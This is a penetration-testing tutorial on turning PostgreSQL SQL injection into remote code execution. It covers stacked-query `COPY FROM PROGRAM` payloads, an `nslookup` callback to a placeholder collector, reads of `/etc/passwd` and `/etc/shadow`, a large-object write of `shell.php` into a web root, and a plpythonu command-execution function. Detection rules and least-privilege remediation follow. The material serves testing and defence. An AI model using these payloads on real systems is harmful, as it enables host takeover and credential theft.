# PostgreSQL Command Execution

MySQL escalates from injection to the operating system through `INTO OUTFILE`. PostgreSQL has richer machinery — a built-in that runs shell commands directly, plus large objects and server-side languages — and each needs its own note because none of the MySQL techniques transfer.

> [!warning] Authorised use only
> Every primitive here executes commands or reads files on the database server with the database process's privileges. This is remote code execution, not data disclosure. Run it only against systems you are authorised to compromise, prove the primitive with an inert command (`id`, a hostname, an OAST callback), and never stage a payload or persist on a target without explicit written scope. The examples below were verified against a local PostgreSQL 18 instance created for the purpose.

---

## Overview

Once you have confirmed PostgreSQL behind an injection point — see [[SQLi-DBMS-Fingerprinting]] for the `LINE n:` caret and `::` cast tells — the escalation path depends entirely on **privilege**, and PostgreSQL's privilege model is not MySQL's:

| Primitive | What it gives | Privilege required |
| --- | --- | --- |
| `COPY … FROM PROGRAM` | **Direct command execution** | superuser, or `pg_execute_server_program` role |
| `COPY … FROM PROGRAM` / `TO PROGRAM` | Read/write files as the DB user | same |
| `pg_read_file()` / `pg_read_binary_file()` | Read any file the server can | superuser, or `pg_read_server_files` |
| Large objects (`lo_import`/`lo_export`) | Read and write arbitrary files | `pg_read_server_files` / `pg_write_server_files` |
| `CREATE FUNCTION … LANGUAGE plpythonu` | Command execution via an untrusted PL | superuser |
| Extension abuse (`dblink`, `postgres_fdw`) | SSRF, internal connections | varies |

The single most important question is therefore *"am I superuser?"* — because `COPY FROM PROGRAM` makes everything else redundant.

```sql
SELECT current_user, usesuper FROM pg_user WHERE usename = current_user;
-- usesuper = t  →  COPY FROM PROGRAM is available; go straight to RCE
```

Classification: [CWE-89](https://cwe.mitre.org/data/definitions/89.html) as the entry point, escalating to [CWE-94](https://cwe.mitre.org/data/definitions/94.html) *Improper Control of Generation of Code* and [CWE-78](https://cwe.mitre.org/data/definitions/78.html) *OS Command Injection*.

---

## How It Works

### `COPY FROM PROGRAM` — the headline primitive

`COPY` normally moves data between a table and a file. Since PostgreSQL 9.3 it also moves data between a table and a **program's stdin/stdout**, which means it runs the program. The output of the command becomes table rows you can then read back:

```sql
-- Executes `id` on the server; its output lands in the table.
CREATE TABLE cmd_output(line text);
COPY cmd_output FROM PROGRAM 'id';
SELECT line FROM cmd_output;
-- uid=... gid=... groups=...   ← command output, exfiltrated in-band
```

Verified live: this returns the database process's `id` output. Delivered through a stacked query — which PostgreSQL permits where the driver does — the whole chain is one payload:

```sql
'; CREATE TABLE x(o text); COPY x FROM PROGRAM 'uname -a'; SELECT o FROM x; --
```

This was widely reported as **CVE-2019-9193**, and the framing matters for a report: the PostgreSQL project rejected it as a vulnerability, because `COPY FROM PROGRAM` is *documented, intended behaviour restricted to superusers and the `pg_execute_server_program` role*. The finding is therefore **"the injected query runs as a superuser"** (or a member of that role), not "PostgreSQL has a bug". Write it that way — the fix is the privilege, not a patch.

### When you are not superuser

Most of the time the application's database role is not a superuser, and the escalation is a role question:

- **`pg_execute_server_program`** — a role that grants `COPY FROM PROGRAM` without full superuser. If the application role is a member, you have command execution anyway.
- **`pg_read_server_files` / `pg_write_server_files`** — file read and write without command execution. Writing a file into a location the web server executes (a PHP file under the document root, a cron directory) turns file-write back into RCE.
- **Neither** — you are limited to the database, and the escalation is finding a *different* account. Cracked credentials, `pg_shadow` if readable, or trust relationships via `dblink`.

Check role membership explicitly:

```sql
SELECT r.rolname
FROM pg_roles r
JOIN pg_auth_members m ON m.roleid = r.oid
JOIN pg_roles u ON u.oid = m.member
WHERE u.rolname = current_user;
```

### Large objects — file read and write without a program

Large objects store binary data and expose import/export helpers that touch the filesystem directly:

```sql
-- Read a file into a large object, then read its bytes back.
SELECT lo_import('/etc/passwd');          -- returns an OID, e.g. 16394
SELECT convert_from(lo_get(16394), 'UTF8');

-- Write a large object's contents out to a path (needs pg_write_server_files).
SELECT lo_export(16394, '/var/www/html/shell.php');
```

Verified live: `lo_import('/etc/hostname')` returns an OID. This is the read/write path when `COPY … PROGRAM` is unavailable, and `lo_export` into a web-executable directory is the standard file-write-to-RCE bridge.

### `pg_read_file` — the direct file read

```sql
SELECT pg_read_file('/etc/passwd');            -- text
SELECT pg_read_binary_file('/etc/shadow');     -- bytea, for non-text
```

Verified live against `/etc/hostname`. Superuser or `pg_read_server_files`. The obvious targets are `postgresql.conf`, `pg_hba.conf` (which reveals the auth model), `.pgpass`, SSH keys, and application configuration holding further credentials.

### Server-side languages — the classic pre-9.3 path

Before `COPY FROM PROGRAM` existed, RCE went through an **untrusted procedural language**:

```sql
CREATE OR REPLACE FUNCTION exec(cmd text) RETURNS text AS $$
  import subprocess
  return subprocess.check_output(cmd, shell=True).decode()
$$ LANGUAGE plpythonu;                 -- 'u' = untrusted; superuser only

SELECT exec('id');
```

`plpythonu`, `plperlu` and C functions all reach the OS. This still works where the language is installed, and it is the fallback when `COPY` is somehow blocked but `CREATE FUNCTION` is not.

### Extensions — SSRF and lateral movement

`dblink` and `postgres_fdw` open connections to other hosts from the database server, which is [[Blind-SSRF|SSRF]] with a database's network position — useful for reaching internal services or cloud metadata even without command execution.

---

## Finding It

**1. Confirm the engine is PostgreSQL** using [[SQLi-DBMS-Fingerprinting]] — the `LINE n:`/caret error format and `::` casts are the fast tells.

**2. Establish your privilege immediately.** It determines everything:

```sql
SELECT current_user, usesuper FROM pg_user WHERE usename = current_user;
SELECT version();                      -- also confirms the major version
```

**3. If superuser, prove command execution with an inert command.** An OAST callback proves it blind, without exfiltrating anything:

```sql
'; CREATE TABLE poc(o text); COPY poc FROM PROGRAM
  'nslookup unique-id.oast.example.net'; --
```

The DNS lookup arriving at your collector proves RCE without a single byte of output coming back — the safest possible proof on a live target.

**4. If not superuser, enumerate roles** with the membership query above, and look for `pg_execute_server_program`, `pg_read_server_files`, `pg_write_server_files`.

**5. Prefer read-only proof over write.** `pg_read_file('/etc/hostname')` or a `SELECT` returning `current_user` demonstrates the primitive without changing the target. Reserve `lo_export` and file writes for when scope explicitly permits.

**6. Map the version to the technique.** `COPY FROM PROGRAM` needs 9.3+; below that, fall back to `plpythonu`/`plperlu`. `pg_read_server_files` as a grantable role is 11+; earlier versions require full superuser for the same functions.

> [!tip] `sqlmap` automates this
> `sqlmap --os-shell` against a PostgreSQL target with sufficient privilege builds the `COPY FROM PROGRAM` chain for you and manages the output table. Understanding the primitive by hand first is what lets you recognise *why* it fails when it does — almost always a privilege or version boundary, which the manual checks above pinpoint. See [[Sqlmap]].

---

## Impact

- **Remote code execution** as the PostgreSQL process user, with its filesystem access, its network position and its secrets.
- **Full server file read**, including `pg_hba.conf`, application configuration, keys and other credential stores — frequently the pivot to the rest of the environment.
- **File write to arbitrary paths**, which becomes RCE the moment a file lands somewhere executed.
- **Lateral movement and SSRF** via `dblink`/`postgres_fdw`, reaching internal services and cloud metadata from inside the perimeter.
- **Database compromise is the floor, not the ceiling.** Unlike a data-only SQL injection, a PostgreSQL injection against a privileged role is host compromise.

---

## Detection

The escalation primitives are things a normal application never does, which makes them cleanly detectable at the database tier.

- **`COPY … PROGRAM`, `lo_import`, `lo_export`, `pg_read_file`, `CREATE FUNCTION … plpythonu/plperlu` in the query log — the decisive rule.** An application issues `SELECT`, `INSERT`, `UPDATE`, `DELETE` and nothing resembling these. Enable `log_statement = 'all'` (or `'mod'` plus explicit auditing) and alert on any of these constructs. It is an exact-match rule with essentially no false positives, because the constructs have no place in application traffic.
- **The database process spawning children — the same signal as OS command injection.** `COPY FROM PROGRAM` makes `postgres` fork a shell. A child process of `postgres` that is `sh`, `bash`, `nslookup`, `curl`, `wget` or any interpreter is command execution in progress, visible via auditd, eBPF or Sysmon regardless of what the database logs.
- **Outbound connections from the database segment.** DNS to unfamiliar domains (the OAST-callback proof), outbound HTTP (`dblink`, `UTL_HTTP`-style), or SMB. A database server's legitimate egress is short and static.
- **`information_schema` and `pg_catalog` enumeration from the application role**, which precedes escalation as the attacker maps roles and files — see [[Using-information_schema-for-SQL-Injection]].
- **`SELECT current_user`, `pg_user`, `pg_roles`, `usesuper` in application queries.** The privilege check an attacker runs first is not one the application performs; its appearance is early reconnaissance.
- **New functions in untrusted languages.** `CREATE FUNCTION` with `LANGUAGE plpythonu`/`plperlu`/`c` is either a deployment event (rare, scheduled, from a known source) or an attack.

> [!warning]
> **The privilege is the vulnerability — and the fix, and the detection boundary.** Every rule above is only necessary because the application connects as a superuser or a member of a server-program/file role. An application role with none of those, running with `NOSUPERUSER` and no dangerous role memberships, cannot execute any of these primitives at all — the injection is then contained to data. Least privilege on the database role is the control that makes the rest of this section a backstop rather than the front line.

---

## Remediation

### 1. Never let the application connect as a superuser — the primary fix

The application's database role is `NOSUPERUSER`, owns only the tables it needs, and is a member of no privileged role — specifically not `pg_execute_server_program`, `pg_read_server_files` or `pg_write_server_files`. With that, `COPY FROM PROGRAM`, the file functions and untrusted-language functions all fail with a permission error, and a SQL injection is contained to data disclosure rather than host compromise.

```sql
CREATE ROLE app_user LOGIN PASSWORD '...' NOSUPERUSER NOCREATEDB NOCREATEROLE;
GRANT SELECT, INSERT, UPDATE, DELETE ON app_schema.some_table TO app_user;
-- and nothing else
```

### 2. Parameterise every query

The escalation is only reachable through an injection point. Prepared statements and an ORM's parameter binding remove the entry point entirely — this is the fix for the SQL injection, of which the RCE is a consequence.

### 3. Remove untrusted procedural languages

`DROP EXTENSION plpythonu; DROP EXTENSION plperlu;` where they are not required. If they are, restrict `CREATE FUNCTION` to trusted roles.

### 4. Restrict the extensions available

`dblink` and `postgres_fdw` grant network reach. Remove them where unused, and where used, constrain the hosts they may reach with network egress controls.

### 5. Restrict egress from the database segment

No outbound DNS to external resolvers, no outbound HTTP, no SMB. This neutralises the OAST-callback proof, the `dblink` SSRF, and any exfiltration channel, and turns every attempt into a blocked-connection log entry.

### 6. Enable statement auditing

`log_statement`, or the `pgaudit` extension for structured auditing, feeding the detection rules above. Auditing does not prevent the attack but it is what makes a successful one visible.

### 7. Keep the file targets out of reach

Run PostgreSQL as a dedicated, unprivileged OS user with no shell and minimal filesystem access, so even a successful `COPY FROM PROGRAM` executes as a heavily constrained account.

---

## References

- [PostgreSQL documentation — COPY](https://www.postgresql.org/docs/current/sql-copy.html)
- [PostgreSQL documentation — Default roles (`pg_execute_server_program`, `pg_read_server_files`, `pg_write_server_files`)](https://www.postgresql.org/docs/current/predefined-roles.html)
- [PostgreSQL documentation — Server-side file functions (`pg_read_file`)](https://www.postgresql.org/docs/current/functions-admin.html#FUNCTIONS-ADMIN-GENFILE)
- [PostgreSQL documentation — Large Objects](https://www.postgresql.org/docs/current/largeobjects.html)
- [PostgreSQL documentation — PL/Python (untrusted)](https://www.postgresql.org/docs/current/plpython.html)
- [PostgreSQL Security — response to CVE-2019-9193 (COPY FROM PROGRAM is intended behaviour)](https://www.postgresql.org/about/news/cve-2019-9193-not-a-security-vulnerability-1935/)
- [pgAudit — PostgreSQL Audit Extension](https://www.pgaudit.org/)
- [CWE-89 — SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-78 — OS Command Injection](https://cwe.mitre.org/data/definitions/78.html)

---

## Related

- [[SQLi-DBMS-Fingerprinting]] — confirming PostgreSQL before attempting any of this.
- [[Dumping-Data-Injection]] — the MySQL escalation path (`INTO OUTFILE`, `LOAD_FILE`) this note is the PostgreSQL counterpart to.
- [[Using-information_schema-for-SQL-Injection]] — the enumeration that precedes escalation.
- [[Sqlmap]] — `--os-shell` and `--os-pwn` automate the `COPY FROM PROGRAM` chain.
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — the DNS callback used to prove RCE blind.
- [[Blind-SSRF]] — where `dblink`/`postgres_fdw` lead.
- [[SQL-Injection(SQLi)]] — the parent technique.
- [[Injection/Readme|Injection Attacks]] — the module hub.
